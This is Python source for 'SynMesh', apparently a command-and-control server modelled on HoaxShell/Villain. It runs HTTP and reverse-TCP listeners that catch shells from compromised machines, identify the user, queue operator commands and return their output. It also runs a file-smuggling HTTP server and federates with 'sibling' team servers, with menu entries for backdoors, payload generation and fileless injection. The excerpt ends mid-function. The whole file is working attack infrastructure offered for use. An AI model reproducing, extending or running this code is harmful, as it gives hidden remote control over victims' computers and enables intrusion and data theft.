class Hoaxshell(BaseHTTPRequestHandler):
    """HTTP server for HoaxShell reverse shell handling"""
    
    server_name = 'HoaxShell Multi-Handler'
    header_id = hoax_settings.header
    server_unique_id = None
    command_pool: Dict[str, List] = {}
    active_shell: Optional[str] = None
    prompt_ready: bool = False
    hoax_prompt: str = ''
    
    @staticmethod
    def set_shell_prompt_ready():
        Hoaxshell.prompt_ready = True
    
    def do_GET(self):
        timestamp = int(time.time())
        session_id = self.headers.get(self.header_id)
        
        # Handle session verification
        if session_id and session_id in SessionManager.legit_session_ids:
            if session_id not in SessionManager.active_sessions:
                self._register_session(session_id, timestamp)
            else:
                SessionManager.active_sessions[session_id]['last_received'] = timestamp
        
        # Process request path
        path = self.path.strip('/')
        
        # Verify execution
        if session_id and self._is_verify_path(path, session_id):
            self._handle_verify(path, session_id)
            return
        
        # Get command
        if session_id and self._is_getcmd_path(path, session_id):
            self._handle_getcmd(session_id)
            return
        
        # Default response
        self.send_response(200)
        self.send_header('Content-Type', 'text/plain')
        self.end_headers()
        self.wfile.write(b'')
    
    def do_POST(self):
        session_id = self.headers.get(self.header_id)
        
        if not session_id or session_id not in SessionManager.legit_session_ids:
            self.send_response(200)
            self.end_headers()
            return
        
        # Handle command output
        if self._is_postres_path(self.path.strip('/'), session_id):
            self._handle_post_output(session_id)
            return
        
        self.send_response(200)
        self.end_headers()
    
    def do_OPTIONS(self):
        """Handle CORS preflight"""
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Headers', self.header_id)
        self.end_headers()
    
    def log_message(self, format, *args):
        pass
    
    def _register_session(self, session_id: str, timestamp: int):
        """Register a new HoaxShell session"""
        components = session_id.split('-')
        if len(components) == 3:
            SessionManager.verify.append(components[0])
            SessionManager.get_cmd.append(components[1])
            SessionManager.post_res.append(components[2])
        
        SessionManager.active_sessions[session_id] = {
            'IP Address': self.client_address[0],
            'Port': self.client_address[1],
            'last_received': timestamp,
            'Status': 'Active',
            'OS Type': SessionManager.legit_session_ids[session_id].get('OS Type', 'Unknown'),
            'Owner': self.server_unique_id,
            'self_owned': True,
            'aliased': False,
            'alias': None,
            'Listener': 'hoaxshell',
            'Shell': SessionManager.legit_session_ids[session_id].get('Shell', 'unix'),
            'Stability': 'Unstable',
            'Computername': 'Unknown',
            'Username': 'Unknown',
            'execution_verified': False
        }
        Hoaxshell.command_pool[session_id] = []
        
        print(f"\r{Colors.GREEN}[Shell]{Colors.END} {session_id} - New session established -> "
              f"{Colors.ORANGE}{self.client_address[0]}{Colors.END} at {get_datetime()}")
    
    def _is_verify_path(self, path: str, session_id: str) -> bool:
        """Check if path is verification endpoint"""
        return (path in SessionManager.verify or 
                (session_id in SessionManager.active_sessions and 
                 not SessionManager.active_sessions[session_id].get('execution_verified', False)))
    
    def _handle_verify(self, path: str, session_id: str):
        """Handle verification request"""
        if session_id in SessionManager.active_sessions:
            SessionManager.active_sessions[session_id]['execution_verified'] = True
            
            # Parse hostname/username from path
            parts = path.split('/')
            if len(parts) >= 3:
                SessionManager.active_sessions[session_id]['Computername'] = parts[1]
                SessionManager.active_sessions[session_id]['Username'] = parts[2]
        
        self.send_response(200)
        self.send_header('Content-Type', 'text/plain')
        self.end_headers()
        self.wfile.write(b'OK')
    
    def _is_getcmd_path(self, path: str, session_id: str) -> bool:
        """Check if path is get command endpoint"""
        return path in SessionManager.get_cmd
    
    def _handle_getcmd(self, session_id: str):
        """Handle get command request"""
        self.send_response(200)
        self.send_header('Content-Type', 'text/plain')
        self.end_headers()
        
        if session_id in Hoaxshell.command_pool and Hoaxshell.command_pool[session_id]:
            cmd = Hoaxshell.command_pool[session_id].pop(0)
            if isinstance(cmd, dict):
                cmd = cmd.get('data', '')
            self.wfile.write(cmd.encode('utf-8'))
        else:
            self.wfile.write(b'None')
    
    def _is_postres_path(self, path: str, session_id: str) -> bool:
        """Check if path is post result endpoint"""
        return path in SessionManager.post_res
    
    def _handle_post_output(self, session_id: str):
        """Handle command output POST"""
        try:
            content_len = int(self.headers.get('Content-Length', 0))
            output = self.rfile.read(content_len)
            
            if output:
                try:
                    output_str = output.decode('utf-8', errors='ignore')
                    if output_str.strip():
                        print(f"\r{Colors.GREEN}{output_str.strip()}{Colors.END}")
                        print()
                    if Hoaxshell.active_shell == session_id:
                        Hoaxshell.set_shell_prompt_ready()
                    else:
                        main_prompt.ready = True
                except:
                    pass
            
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b'OK')
        except:
            pass

    @staticmethod
    def activate_shell(session_id: str):
        """Activate interactive shell for a session"""
        if session_id not in SessionManager.active_sessions:
            print(f"{Colors.RED}Session not found.{Colors.END}")
            return
        
        Hoaxshell.active_shell = session_id
        Hoaxshell.prompt_ready = True
        
        # Set prompt
        data = SessionManager.active_sessions[session_id]
        os_type = data.get('OS Type', 'Unknown')
        hostname = data.get('Computername', 'Unknown')
        username = data.get('Username', 'Unknown')
        
        if os_type == 'Windows':
            Hoaxshell.hoax_prompt = f"{hostname}\\{username}> "
        else:
            Hoaxshell.hoax_prompt = f"{username}@{hostname}: "
        
        print(f"\n{Colors.GREEN}Interactive shell activated.{Colors.END}")
        print(f"{Colors.DIM}Type 'exit' or press Ctrl+C to exit.{Colors.END}\n")
        
        # Start shell loop
        try:
            while Hoaxshell.active_shell == session_id:
                if Hoaxshell.prompt_ready:
                    user_input = input(Hoaxshell.hoax_prompt)
                    
                    if user_input.strip().lower() in ['exit', 'quit']:
                        break
                    
                    Hoaxshell.prompt_ready = False
                    Hoaxshell.command_pool[session_id].append({'data': user_input, 'issuer': 'self', 'quiet': False})
                
                time.sleep(0.1)
        except KeyboardInterrupt:
            pass
        finally:
            Hoaxshell.active_shell = None
            Hoaxshell.prompt_ready = False
            Hoaxshell.hoax_prompt = ''
            main_prompt.ready = True
            print()

# =============================================================================
# Core Server
# =============================================================================

class CoreServer:
    """Main server for sibling connections and session management"""
    
    server_name = 'Team Server'
    server_id = str(uuid4()).replace('-', '')
    hostname = socket.gethostname()
    listening = True
    sibling_servers: Dict[str, Dict] = {}
    acknowledged_servers: List[str] = []
    requests: Dict[str, bool] = {}
    
    CONNECT_SYN = b'\x4f\x86\x2f\x7b'
    CONNECT_ACK = b'\x5b\x2e\x42\x6d'
    CONNECT_DENY = b'\x3c\xc3\x86\xde'
    
    @classmethod
    def get_server_id(cls) -> str:
        return cls.server_id
    
    def start(self):
        """Start the core server"""
        try:
            server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            server_socket.bind((core_settings.bind_address, core_settings.bind_port))
            server_socket.listen()
            
            print(f"{Colors.ORANGE}{core_settings.bind_address}:{core_settings.bind_port}{Colors.END} :: {self.server_name}")
            
            while self.listening:
                conn, addr = server_socket.accept()
                threading.Thread(target=self._handle_connection, args=(conn, addr), daemon=True).start()
                
        except OSError:
            print(f"{Colors.RED}Failed to start {self.server_name}. Port {core_settings.bind_port} in use.{Colors.END}")
            sys.exit(1)
        except Exception as e:
            print(f"{Colors.RED}Failed to start {self.server_name}: {e}{Colors.END}")
            sys.exit(1)
    
    def _handle_connection(self, conn: socket.socket, addr: tuple):
        """Handle incoming connection"""
        try:
            raw_data = self._recv_msg(conn)
            if not raw_data:
                return
            
            # Connection request
            if raw_data == self.CONNECT_SYN:
                self._handle_connect_request(conn, addr)
                return
            
            # Data from sibling server
            if addr[0] in self.acknowledged_servers:
                self._handle_sibling_data(conn, addr, raw_data)
                return
            
            conn.close()
        except Exception:
            conn.close()
    
    def _recv_msg(self, sock: socket.socket) -> Optional[bytes]:
        """Receive message with length prefix"""
        try:
            raw_len = sock.recv(4)
            if not raw_len:
                return None
            msg_len = struct.unpack('>I', raw_len)[0]
            return self._recv_all(sock, msg_len)
        except:
            return None
    
    def _recv_all(self, sock: socket.socket, n: int) -> bytes:
        """Receive exactly n bytes"""
        data = bytearray()
        while len(data) < n:
            packet = sock.recv(n - len(data))
            if not packet:
                break
            data.extend(packet)
        return bytes(data)
    
    def _send_msg(self, sock: socket.socket, msg: bytes):
        """Send message with length prefix"""
        sock.sendall(struct.pack('>I', len(msg)) + msg)
    
    def _handle_connect_request(self, conn: socket.socket, addr: tuple):
        """Handle connection request from potential sibling"""
        if addr[0] in self.acknowledged_servers:
            self._send_msg(conn, self.CONNECT_DENY)
            conn.close()
            return
        
        request_id = ''.join(str(random.randint(0, 9)) for _ in range(4))
        self.requests[request_id] = False
        
        if core_settings.insecure:
            self.acknowledged_servers.append(addr[0])
            self._send_msg(conn, self.CONNECT_ACK)
            return
        
        print(f"\r{Colors.ORANGE}[!]{Colors.END} Connection request from {Colors.ORANGE}{addr[0]}{Colors.END}")
        print(f"{Colors.DIM}Type {Colors.CYAN}{request_id}{Colors.DIM} to accept (10 seconds){Colors.END}")
        
        start_time = time.time()
        while time.time() - start_time < 10:
            if self.requests.get(request_id, False):
                self.acknowledged_servers.append(addr[0])
                self._send_msg(conn, self.CONNECT_ACK)
                return
            time.sleep(0.1)
        
        self._send_msg(conn, self.CONNECT_DENY)
        conn.close()
        print(f"{Colors.YELLOW}Connection request from {addr[0]} denied.{Colors.END}")
    
    def _handle_sibling_data(self, conn: socket.socket, addr: tuple, raw_data: bytes):
        """Handle data from sibling server"""
        try:
            data = raw_data.decode('utf-8', errors='ignore')
            
            # Check if valid sibling ID
            if ':' in data:
                parts = data.split(':')
                if len(parts) >= 3 and is_valid_uuid(parts[0]):
                    sibling_id = parts[0]
                    port = int(parts[1])
                    hostname = parts[2]
                    
                    self.sibling_servers[sibling_id] = {
                        'Hostname': hostname,
                        'Server IP': addr[0],
                        'Server Port': port,
                        'Status': 'Active'
                    }
                    self.acknowledged_servers.remove(addr[0])
                    self._send_msg(conn, f"{self.server_id}:{self.hostname}".encode())
                    print(f"{Colors.GREEN}Connected to sibling: {hostname} ({addr[0]}){Colors.END}")
                    return
            
            # Try to decrypt and handle encapsulated message
            sibling_id = self._get_sibling_id(addr[0])
            if sibling_id:
                decrypted = self._decrypt_message(sibling_id, raw_data)
                if decrypted:
                    self._process_encapsulated(conn, sibling_id, decrypted)
                    return
            
            conn.close()
        except:
            conn.close()
    
    def _get_sibling_id(self, ip: str) -> Optional[str]:
        """Get sibling ID by IP"""
        for sid, data in self.sibling_servers.items():
            if data['Server IP'] == ip:
                return sid
        return None
    
    def _decrypt_message(self, sibling_id: str, data: bytes) -> Optional[str]:
        """Decrypt message from sibling"""
        try:
            return decrypt_msg(sibling_id.encode(), data, self.server_id[:16].encode())
        except:
            return None
    
    def _process_encapsulated(self, conn: socket.socket, sibling_id: str, data: str):
        """Process encapsulated message"""
        try:
            # Parse encapsulated data
            capsule_data = literal_eval(data)
            if not isinstance(capsule_data, dict):
                return
            
            capsule = list(capsule_data.keys())[0]
            payload = capsule_data[capsule]
            
            # Handle different capsule types
            if capsule == 'exec_command':
                self._handle_exec_command(conn, sibling_id, payload)
            elif capsule == 'command_output':
                self._handle_command_output(conn, sibling_id, payload)
            elif capsule == 'new_session':
                self._handle_new_session(conn, sibling_id, payload)
            elif capsule == 'session_terminated':
                self._handle_session_terminated(conn, sibling_id, payload)
            elif capsule == 'ping':
                self._send_msg(conn, self._encrypt_ack(sibling_id))
            else:
                # Generic response
                self._send_msg(conn, self._encrypt_ack(sibling_id))
        except:
            pass
    
    def _encrypt_ack(self, sibling_id: str) -> bytes:
        """Encrypt acknowledgment message"""
        ack = str({'ACKNOWLEDGED': {'status': 'ok'}})
        return encrypt_msg(self.server_id.encode(), ack, sibling_id[:16].encode())
    
    def _handle_exec_command(self, conn: socket.socket, sibling_id: str, payload: dict):
        """Handle command execution request from sibling"""
        session_id = payload.get('session_id')
        command = payload.get('command', '')
        
        if session_id in SessionManager.active_sessions:
            if session_id in Hoaxshell.command_pool:
                Hoaxshell.command_pool[session_id].append(command)
                self._send_msg(conn, self._encrypt_ack(sibling_id))
            else:
                self._send_msg(conn, self._encrypt_ack(sibling_id))
        else:
            self._send_msg(conn, self._encrypt_ack(sibling_id))
    
    def _handle_command_output(self, conn: socket.socket, sibling_id: str, payload: list):
        """Handle command output from sibling"""
        if payload and len(payload) >= 2:
            output = payload[0]
            session_id = payload[2] if len(payload) > 2 else None
            
            if output and output.strip():
                print(f"\r{Colors.GREEN}{output.strip()}{Colors.END}")
                print()
            
            # Restore prompt
            if Hoaxshell.active_shell:
                Hoaxshell.set_shell_prompt_ready()
            else:
                main_prompt.ready = True
        
        self._send_msg(conn, self._encrypt_ack(sibling_id))
    
    def _handle_new_session(self, conn: socket.socket, sibling_id: str, payload: dict):
        """Handle new session notification from sibling"""
        session_id = payload.get('session_id')
        if session_id:
            # Store session data
            data = payload.copy()
            data.pop('session_id', None)
            data['Owner'] = sibling_id
            data['self_owned'] = False
            
            if session_id not in SessionManager.active_sessions:
                SessionManager.active_sessions[session_id] = data
                print(f"{Colors.GREEN}[Shell]{Colors.END} {session_id} - New session from sibling "
                      f"{Colors.ORANGE}{self.sibling_servers.get(sibling_id, {}).get('Hostname', 'Unknown')}{Colors.END}")
        
        self._send_msg(conn, self._encrypt_ack(sibling_id))
    
    def _handle_session_terminated(self, conn: socket.socket, sibling_id: str, payload: dict):
        """Handle session termination notification from sibling"""
        session_id = payload.get('session_id')
        if session_id and session_id in SessionManager.active_sessions:
            SessionManager.active_sessions.pop(session_id, None)
            print(f"{Colors.YELLOW}Session {session_id} terminated by sibling.{Colors.END}")
            
            if Hoaxshell.active_shell == session_id:
                Hoaxshell.active_shell = None
                Hoaxshell.prompt_ready = False
                main_prompt.ready = True
        
        self._send_msg(conn, self._encrypt_ack(sibling_id))

# =============================================================================
# HTTP File Smuggler
# =============================================================================

class FileSmugglerHttpHandler(BaseHTTPRequestHandler):
    """HTTP handler for file smuggling"""
    
    def do_GET(self):
        ticket = self.path.strip('/')
        if ticket in FileSmuggler.file_transfer_tickets:
            data = FileSmuggler.file_transfer_tickets[ticket]['data']
            self.send_response(200)
            self.end_headers()
            self.wfile.write(data)
            FileSmuggler.file_transfer_tickets[ticket]['lifespan'] -= 1
            if FileSmuggler.file_transfer_tickets[ticket]['lifespan'] <= 0:
                del FileSmuggler.file_transfer_tickets[ticket]
        else:
            self.send_response(404)
            self.end_headers()
    
    def log_message(self, format, *args):
        pass

class FileSmuggler:
    """HTTP file smuggler service"""
    
    server_name = 'HTTP File Smuggler'
    file_transfer_tickets: Dict[str, Dict] = {}

# =============================================================================
# Main Application
# =============================================================================

class SynMesh:
    """Main SynMesh application with military-grade UI"""
    
    def __init__(self):
        self.running = True
        self.core = CoreServer()
        self.payload_gen = PayloadGenerator()
        self.sessions = SessionManager()
        self.start_time = datetime.now()
        self.interface = None
        self.ip = None
        
    def start(self):
        """Start the application with cinematic sequence"""
        # Clear screen
        os.system('clear' if os.name == 'posix' else 'cls')
        
        # Phase 1: Banner
        print_banner()
        time.sleep(0.5)
        
        # Phase 2: System Information
        print(f"{Colors.BOLD}{Colors.CYAN}System Information{Colors.END}")
        print(f"{Colors.GRAY}{'─' * 50}{Colors.END}")
        
        # OS Detection
        os_name = get_system_type()
        print_status_line('Operating System', os_name, 'info')
        
        # Python Version
        print_status_line('Python Version', sys.version.split()[0], 'info')
        
        # Terminal Size
        cols, rows = get_terminal_size()
        print_status_line('Terminal Size', f'{cols}x{rows}', 'info')
        
        # User
        try:
            user = os.getenv('USER') or os.getenv('USERNAME') or 'unknown'
            print_status_line('User', user, 'info')
        except:
            pass
        
        print()
        time.sleep(0.5)
        
        # Phase 3: Dependency Checks
        print(f"{Colors.BOLD}{Colors.CYAN}Dependency Verification{Colors.END}")
        print(f"{Colors.GRAY}{'─' * 50}{Colors.END}")
        
        deps = {
            'netifaces': 'Network Interface Detection',
            'Crypto': 'Encryption Support',
            'readline': 'Command Line Interface'
        }
        
        all_ok = True
        for dep, desc in deps.items():
            try:
                if dep == 'Crypto':
                    import Cryptodome
                elif dep == 'netifaces':
                    import netifaces
                else:
                    import readline
                print(f"  {Colors.GREEN}✓{Colors.END} {desc} {Colors.DIM}[OK]{Colors.END}")
            except ImportError:
                print(f"  {Colors.RED}✗{Colors.END} {desc} {Colors.DIM}[MISSING]{Colors.END}")
                all_ok = False
        
        if not all_ok:
            print(f"\n{Colors.RED}Missing dependencies. Install: pip install netifaces pycryptodome{Colors.END}")
            sys.exit(1)
        
        print()
        time.sleep(0.5)
        
        # Phase 4: Network Interface Detection
        print(f"{Colors.BOLD}{Colors.CYAN}Network Interface Detection{Colors.END}")
        print(f"{Colors.GRAY}{'─' * 50}{Colors.END}")
        
        self.interface, self.ip = self._select_interface()
        if not self.interface:
            print(f"{Colors.RED}No suitable network interface found.{Colors.END}")
            sys.exit(1)
        
        print_status_line('Selected Interface', f'{self.interface} ({self.ip})', 'success')
        print()
        time.sleep(0.5)
        
        # Phase 5: Service Initialization
        print(f"{Colors.BOLD}{Colors.CYAN}Service Initialization{Colors.END}")
        print(f"{Colors.GRAY}{'─' * 50}{Colors.END}")
        
        # Start Core Server
        print_loading_animation('Starting Core Server', 0.5)
        threading.Thread(target=self.core.start, daemon=True).start()
        
        # Start Hoaxshell
        print_loading_animation('Starting HoaxShell Handler', 0.5)
        self._start_hoaxshell()
        
        # Start Reverse TCP Handler
        print_loading_animation('Starting Reverse TCP Handler', 0.5)
        self._start_tcp_handler()
        
        # Start File Smuggler
        print_loading_animation('Starting HTTP File Smuggler', 0.5)
        self._start_file_smuggler()
        
        print()
        time.sleep(0.5)
        
        # Phase 6: Dashboard
        self._print_dashboard()
        
        # Main command loop
        self._command_loop()
    
    def _select_interface(self) -> Tuple[Optional[str], Optional[str]]:
        """Select network interface with automatic detection"""
        # Try auto-detection first
        interface = NetworkInterfaceManager.get_preferred_interface()
        if interface:
            ip = NetworkInterfaceManager.get_interface_ip(interface)
            if ip:
                print_status_line('Auto-detected', f'{interface} ({ip})', 'success')
                return interface, ip
        
        # Interactive selection
        return NetworkInterfaceManager.list_interactive()
    
    def _start_hoaxshell(self):
        """Start Hoaxshell server"""
        port = hoax_settings.bind_port_ssl if hoax_settings.ssl_support else hoax_settings.bind_port
        
        try:
            httpd = HTTPServer((hoax_settings.bind_address, port), Hoaxshell)
            Hoaxshell.server_unique_id = self.core.server_id
            
            if hoax_settings.ssl_support and hoax_settings.certfile and hoax_settings.keyfile:
                context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
                context.load_cert_chain(hoax_settings.certfile, hoax_settings.keyfile)
                httpd.socket = context.wrap_socket(httpd.socket, server_side=True)
            
            threading.Thread(target=httpd.serve_forever, daemon=True).start()
            print(f"  {Colors.GREEN}✓{Colors.END} HoaxShell Multi-Handler {Colors.DIM}[{hoax_settings.bind_address}:{port}]{Colors.END}")
        except Exception as e:
            print(f"  {Colors.RED}✗{Colors.END} HoaxShell Multi-Handler {Colors.DIM}[{e}]{Colors.END}")
    
    def _start_tcp_handler(self):
        """Start reverse TCP handler"""
        try:
            tcp_server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            tcp_server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            tcp_server.bind((tcp_settings.bind_address, tcp_settings.bind_port))
            tcp_server.listen()
            
            def handle_tcp():
                while True:
                    try:
                        conn, addr = tcp_server.accept()
                        threading.Thread(target=self._handle_tcp_session, args=(conn, addr), daemon=True).start()
                    except:
                        break
            
            threading.Thread(target=handle_tcp, daemon=True).start()
            print(f"  {Colors.GREEN}✓{Colors.END} Reverse TCP Multi-Handler {Colors.DIM}[{tcp_settings.bind_address}:{tcp_settings.bind_port}]{Colors.END}")
        except Exception as e:
            print(f"  {Colors.RED}✗{Colors.END} Reverse TCP Multi-Handler {Colors.DIM}[{e}]{Colors.END}")
    
    def _start_file_smuggler(self):
        """Start file smuggler"""
        try:
            httpd = HTTPServer((file_settings.bind_address, file_settings.bind_port), FileSmugglerHttpHandler)
            threading.Thread(target=httpd.serve_forever, daemon=True).start()
            print(f"  {Colors.GREEN}✓{Colors.END} HTTP File Smuggler {Colors.DIM}[{file_settings.bind_address}:{file_settings.bind_port}]{Colors.END}")
        except Exception as e:
            print(f"  {Colors.RED}✗{Colors.END} HTTP File Smuggler {Colors.DIM}[{e}]{Colors.END}")
    
    def _print_dashboard(self):
        """Print the main dashboard"""
        cols, _ = get_terminal_size()
        cols = min(cols, 120)
        
        print(f"{Colors.BOLD}{Colors.CYAN}{'═' * cols}{Colors.END}")
        print(f"{Colors.BOLD}{Colors.CYAN}{' ' * ((cols - 22) // 2)}SYNMESH COMMAND CENTER{Colors.END}")
        print(f"{Colors.BOLD}{Colors.CYAN}{'═' * cols}{Colors.END}")
        
        # Status row
        uptime = str(datetime.now() - self.start_time).split('.')[0]
        status_color = Colors.GREEN if self.running else Colors.RED
        status_text = f"{status_color}● ONLINE{Colors.END}"
        
        print(f"\n{Colors.BOLD}Status:{Colors.END} {status_text}  "
              f"{Colors.BOLD}Uptime:{Colors.END} {uptime}  "
              f"{Colors.BOLD}Sessions:{Colors.END} {len(SessionManager.active_sessions)}  "
              f"{Colors.BOLD}Interface:{Colors.END} {self.interface} ({self.ip})")
        
        # Quick stats
        siblings = len(CoreServer.sibling_servers)
        active = sum(1 for s in SessionManager.active_sessions.values() if s.get('Status') == 'Active')
        pending = sum(1 for s in SessionManager.active_sessions.values() if s.get('Status') == 'Pending')
        
        print(f"\n{Colors.BOLD}Quick Stats:{Colors.END}  "
              f"{Colors.GREEN}Active: {active}{Colors.END}  "
              f"{Colors.YELLOW}Pending: {pending}{Colors.END}  "
              f"{Colors.BLUE}Siblings: {siblings}{Colors.END}  "
              f"{Colors.ORANGE}Total: {len(SessionManager.active_sessions)}{Colors.END}")
        
        print(f"\n{Colors.BOLD}{Colors.CYAN}{'─' * cols}{Colors.END}")
        
        # Menu
        print(f"{Colors.BOLD}Main Menu:{Colors.END}")
        menu_items = [
            ('1', 'Sessions', 'List active sessions'),
            ('2', 'Backdoors', 'List backdoor types'),
            ('3', 'Generate', 'Generate payloads'),
            ('4', 'Connect', 'Connect to sibling'),
            ('5', 'Shell', 'Open interactive shell'),
            ('6', 'Alias', 'Set session alias'),
            ('7', 'Kill', 'Terminate session'),
            ('8', 'Upload', 'Upload files'),
            ('9', 'Inject', 'Fileless execution'),
            ('0', 'Help', 'Command reference'),
            ('q', 'Exit', 'Quit SynMesh')
        ]
        
        # Display menu in columns
        col_count = 2
        rows = (len(menu_items) + col_count - 1) // col_count
        for i in range(rows):
            line = ""
            for j in range(col_count):
                idx = i + j * rows
                if idx < len(menu_items):
                    num, name, desc = menu_items[idx]
                    line += f"  [{Colors.GREEN}{num}{Colors.END}] {Colors.BOLD}{name}{Colors.END} {Colors.DIM}{desc}{Colors.DIM}  "
            print(line)
        
        print(f"\n{Colors.BOLD}{Colors.CYAN}{'─' * cols}{Colors.END}")
        print(f"{Colors.DIM}[Ctrl+C] Exit  [Tab] Autocomplete  [Up/Down] History{Colors.END}")
        print()
    
    def _handle_tcp_session(self, conn: socket.socket, addr: tuple):
        """Handle TCP reverse shell session"""
        session_id = f"{uuid4().hex[:6]}-{uuid4().hex[:6]}-{uuid4().hex[:6]}"
        Hoaxshell.command_pool[session_id] = []
        
        try:
            # Get initial response
            conn.settimeout(3)
            data = conn.recv(4096).decode('utf-8', errors='ignore')
            
            # Send whoami
            conn.send(b'whoami\n')
            time.sleep(0.5)
            user_data = conn.recv(4096).decode('utf-8', errors='ignore')
            
            # Determine OS
            if 'Microsoft' in data or 'Windows' in data or 'PS ' in user_data:
                os_type = 'Windows'
                shell = 'powershell.exe'
                if 'cmd.exe' in data.lower() or 'C:\\' in data:
                    shell = 'cmd.exe'
            else:
                os_type = 'Linux'
                shell = 'unix'
                if '$' in data or '#' in data:
                    shell = 'unix'
            
            # Parse username
            username = 'Unknown'
            if '\\' in user_data:
                parts = user_data.strip().split('\\')
                if len(parts) >= 2:
                    username = parts[-1].strip()
            elif '@' in user_data:
                username = user_data.strip().split('@')[0]
            
            # Create session
            SessionManager.active_sessions[session_id] = {
                'IP Address': addr[0],
                'Port': addr[1],
                'Status': 'Active',
                'OS Type': os_type,
                'Owner': self.core.server_id,
                'self_owned': True,
                'aliased': False,
                'alias': None,
                'Listener': 'reverse tcp',
                'Shell': shell,
                'Stability': 'Stable',
                'Computername': addr[0],
                'Username': username,
                'last_issued_cmd': ''
            }
            
            print(f"\r{Colors.GREEN}[Shell]{Colors.END} {session_id} - New session established -> "
                  f"{Colors.ORANGE}{addr[0]}{Colors.END} at {get_datetime()}")
            
            # Keep session alive
            while session_id in SessionManager.active_sessions:
                # Check for commands
                if session_id in Hoaxshell.command_pool and Hoaxshell.command_pool[session_id]:
                    cmd = Hoaxshell.command_pool[session_id].pop(0)
                    if isinstance(cmd, dict):
                        cmd = cmd.get('data', '')
                    
                    conn.send(f"{cmd}\n".encode())
                    time.sleep(0.3)
                    
                    # Receive output
                    output = b''
                    conn.settimeout(2)
                    while True:
                        try:
                            chunk = conn.recv(4096)
                            if chunk:
                                output += chunk
                            else:
                                break
                        except socket.timeout:
                            break
                    
                    if output:
                        try:
                            output_str = output.decode('utf-8', errors='ignore')
                            if output_str.strip():
                                print(f"\r{Colors.GREEN}{output_str.strip()}{Colors.END}")
                                print()
                        except:
                            pass
                    
                    if Hoaxshell.active_shell == session_id:
                        Hoaxshell.set_shell_prompt_ready()
                    else:
                        main_prompt.ready = True
                
                time.sleep(0.1)
        
        except Exception as e:
            print(f"{Colors.YELLOW}TCP session {session_id} ended: {e}{Colors.END}")
        finally:
            conn.close()
            SessionManager.active_sessions.pop(session_id, None)
    
    def _command_loop(self):
        """Main command loop"""
        while self.running:
            try:
                if main_prompt.ready:
                    user_input = input(main_prompt.prompt)
                    
                    if not user_input.strip():
                        continue
                    
                    # Parse command
                    parts = user_input.split()
                    cmd = parts[0].lower()
                    args = parts[1:] if len(parts) > 1 else []
                    
                    # Handle commands
                    if cmd == 'help':
                        if args:
                            CommandHelp.print_help(args[0])
                        else:
                            CommandHelp.print_help()
                    
                    elif cmd == 'sessions':
                        SessionManager.list_sessions()
                    
                    elif cmd == 'backdoors':
                        SessionManager.list_backdoors()
                    
                    elif cmd == 'siblings':
                        if CoreServer.sibling_servers:
                            rows = []
                            for sid, data in CoreServer.sibling_servers.items():
                                rows.append({
                                    'Sibling ID': sid[:8] + '...',
                                    'Server IP': data.get('Server IP', 'Unknown'),
                                    'Hostname': data.get('Hostname', 'Unknown'),
                                    'Status': data.get('Status', 'Unknown')
                                })
                            print_table(rows, ['Sibling ID', 'Server IP', 'Hostname', 'Status'], 'Connected Siblings')
                        else:
                            print(f"{Colors.ORANGE}No sibling servers connected.{Colors.END}")
                    
                    elif cmd == 'connect':
                        if len(args) >= 2:
                            self._connect_sibling(args[0], args[1])
                        else:
                            print(f"{Colors.RED}Usage: connect <IP> <PORT>{Colors.END}")
                    
                    elif cmd == 'generate':
                        if args:
                            self.payload_gen.generate_payload(args)
                        else:
                            print(f"{Colors.RED}Usage: generate payload=<TEMPLATE> lhost=<INTERFACE>{Colors.END}")
                    
                    elif cmd == 'shell':
                        if args:
                            session_id = SessionManager.get_session_id(args[0])
                            if session_id:
                                Hoaxshell.activate_shell(session_id)
                            else:
                                print(f"{Colors.RED}Session not found.{Colors.END}")
                        else:
                            print(f"{Colors.RED}Usage: shell <SESSION_ID or ALIAS>{Colors.END}")
                    
                    elif cmd == 'alias':
                        if len(args) >= 2:
                            alias, session_id = args[0], args[1]
                            sid = SessionManager.get_session_id(session_id)
                            if sid and session_id in SessionManager.active_sessions:
                                if alias not in [d.get('alias') for d in SessionManager.active_sessions.values() if d.get('aliased')]:
                                    SessionManager.active_sessions[sid]['alias'] = alias
                                    SessionManager.active_sessions[sid]['aliased'] = True
                                    print(f"{Colors.GREEN}Alias set: {alias} -> {sid}{Colors.END}")
                                else:
                                    print(f"{Colors.RED}Alias already in use.{Colors.END}")
                            else:
                                print(f"{Colors.RED}Session not found.{Colors.END}")
                        else:
                            print(f"{Colors.RED}Usage: alias <ALIAS> <SESSION_ID>{Colors.END}")
                    
                    elif cmd == 'kill':
                        if args:
                            session_id = SessionManager.get_session_id(args[0])
                            if session_id:
                                SessionManager.kill_session(session_id)
                            else:
                                print(f"{Colors.RED}Session not found.{Colors.END}")
                        else:
                            print(f"{Colors.RED}Usage: kill <SESSION_ID or ALIAS>{Colors.END}")
                    
                    elif cmd == 'clear':
                        os.system('clear' if os.name == 'posix' else 'cls')
                        self._print_dashboard()
                    
                    elif cmd == 'exit':
                        self._exit()
                    
                    elif cmd == 'flee':
                        self._flee()
                    
                    elif cmd == 'upload':
                        self._handle_upload(args)
                    
                    elif cmd == 'inject':
                        self._handle_inject(args)
                    
                    else:
                        print(f"{Colors.RED}Unknown command: {cmd}{Colors.END}")
                        print(f"{Colors.DIM}Type 'help' for available commands.{Colors.END}")
            
            except KeyboardInterrupt:
                self._exit()
            except Exception as e:
                print(f"{Colors.RED}Error: {e}{Colors.END}")
    
    def _connect_sibling(self, ip: str, port: str):
        """Connect to sibling server"""
        try:
            port = int(port)
            if not is_valid_ip(ip):
                print(f"{Colors.RED}Invalid IP address.{Colors.END}")
                return
            
            # Check if already connected
            for sid, data in CoreServer.sibling_servers.items():
                if data['Server IP'] == ip and data['Server Port'] == port:
                    print(f"{Colors.YELLOW}Already connected to {ip}:{port}{Colors.END}")
                    return
            
            # Send connection request
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            sock.connect((ip, port))
            
            # Send SYN
            sock.sendall(struct.pack('>I', len(CoreServer.CONNECT_SYN)) + CoreServer.CONNECT_SYN)
            response = self.core._recv_msg(sock)
            
            if response == CoreServer.CONNECT_ACK:
                # Send identity
